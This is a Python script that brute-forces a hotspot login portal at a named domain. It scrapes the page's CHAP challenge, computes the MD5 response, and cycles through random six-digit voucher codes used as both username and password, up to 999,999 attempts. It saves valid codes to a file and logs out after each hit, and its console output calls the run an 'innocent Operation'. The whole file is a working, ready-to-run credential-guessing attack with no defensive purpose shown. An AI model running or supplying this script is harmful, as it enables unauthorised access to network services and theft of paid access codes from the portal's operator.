import re
import hashlib
import requests
import os
import secrets
from bs4 import BeautifulSoup

TARGET_DOMAIN = "http://mgz.net/"
TARGET_URL = f"{TARGET_DOMAIN}/login"
LOGOUT_URL = f"{TARGET_DOMAIN}/logout"
MAX_ATTEMPT = 999999
TRIED_FILE = "invalid_codes.txt"

def load_tried_codes(file_path=TRIED_FILE):
    """
    Reads a file with one code per line and creates (code, code) tuples.
    """
    tried_codes = []
    if os.path.exists(file_path): 
        with open(file_path, "r", encoding="utf-8") as file:
            for line in file:
                code = line.strip()
                if code:  # Ignores empty lines
                    tried_codes.append(code)
    return tried_codes
    

def check_credentials(session, username, password):
    """
    Handles a single challenge-response cycle for a given username and password.
    Returns True if login succeeds, False otherwise.
    """
    # 1. Clear previous session cookies to get a fresh CHAP challenge
    session.cookies.clear()

    # 2. Fetch the login page for the fresh challenge
    response = session.get(TARGET_URL)
    html_content = response.text

    match = re.search(r"hexMD5\('([^']+)'\s*\+\s*document\.login\.password\.value\s*\+\s*'([^']+)'\)", html_content)
    if not match:
        raise ValueError("Could not parse CHAP ID or challenge string from page.")

    chap_id_str = match.group(1)
    challenge_str = match.group(2)

    # 3. Convert octal escape sequences into raw bytes
    chap_id_bytes = chap_id_str.encode('latin1').decode('unicode-escape').encode('latin1')
    challenge_bytes = challenge_str.encode('latin1').decode('unicode-escape').encode('latin1')

    # 4. Compute MD5 Hash
    payload_bytes = chap_id_bytes + password.encode('utf-8') + challenge_bytes
    hashed_password = hashlib.md5(payload_bytes).hexdigest()

    # 5. Submit POST request
    post_data = {
        'username': username,
        'password': hashed_password,
        'dst': '',
        'popup': 'true'
    }
    
    post_response = session.post(TARGET_URL, data=post_data)

    # 6. Parse response
    soup = BeautifulSoup(post_response.text, 'html.parser')
    error_div = soup.find('p', class_='info alert')

    if error_div and error_div.text.strip():
        print(f"[!] {error_div} on code: {post_data}")
        return False
    return True
    
def force_logout(url=LOGOUT_URL):
    params = {"erase-cookie": "True"}
    response = requests.get(url, params)
    
    if response.status_code == 200:
        print("[+] Logout Successfully!")
    else:
        print(f"[!] Logout Failed, Status Code :{response.status_code}")
        
if __name__ == "__main__":
    # Load used codes
    tried_codes = load_tried_codes(TRIED_FILE)
    
    print(f"[+] Loaded {len(tried_codes)} from {TRIED_FILE}")
    
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0"
    })

    results = {"valid": [], "invalid": []}
    print("[+] Starting innocent Operation")
    for _ in range(MAX_ATTEMPT):
        username = f"{secrets.randbelow(1000000):06d}"
        if username in tried_codes:
            continue
        #username = "463628"
        # password is blank for kyaw copier only
        #password = ""
        
        # password is the same as username
        password = username
        
        try:
            is_valid = check_credentials(session, username, password)
            if is_valid:
                print(f"[+] VALID: {username}")
                results["valid"].append(username)
                force_logout()
                with open("valid_codes.txt", "a") as f:
                    f.write(f"{username}\n")
            else:
                #print(f"[-] INVALID: {username}")
                results["invalid"].append(username)
        except Exception as e:
            print(f"[!] ERROR testing {username}: {e}")
        except KeyboardInterrupt:
            print(f"[+] User Exited!")
            break
            
        finally:
            # save invalid codes so that it skip tried codes
            with open("invalid_codes.txt", "a", encoding="utf-8") as f:
                for code in results["invalid"]:
                    f.write(f"{code}\n")
                    
    

    print("\n--- Summary ---")
    print(f"Valid: {len(results['valid'])} (saved to valid_codes.txt)")
    print(f"Invalid: {len(results['invalid'])}")





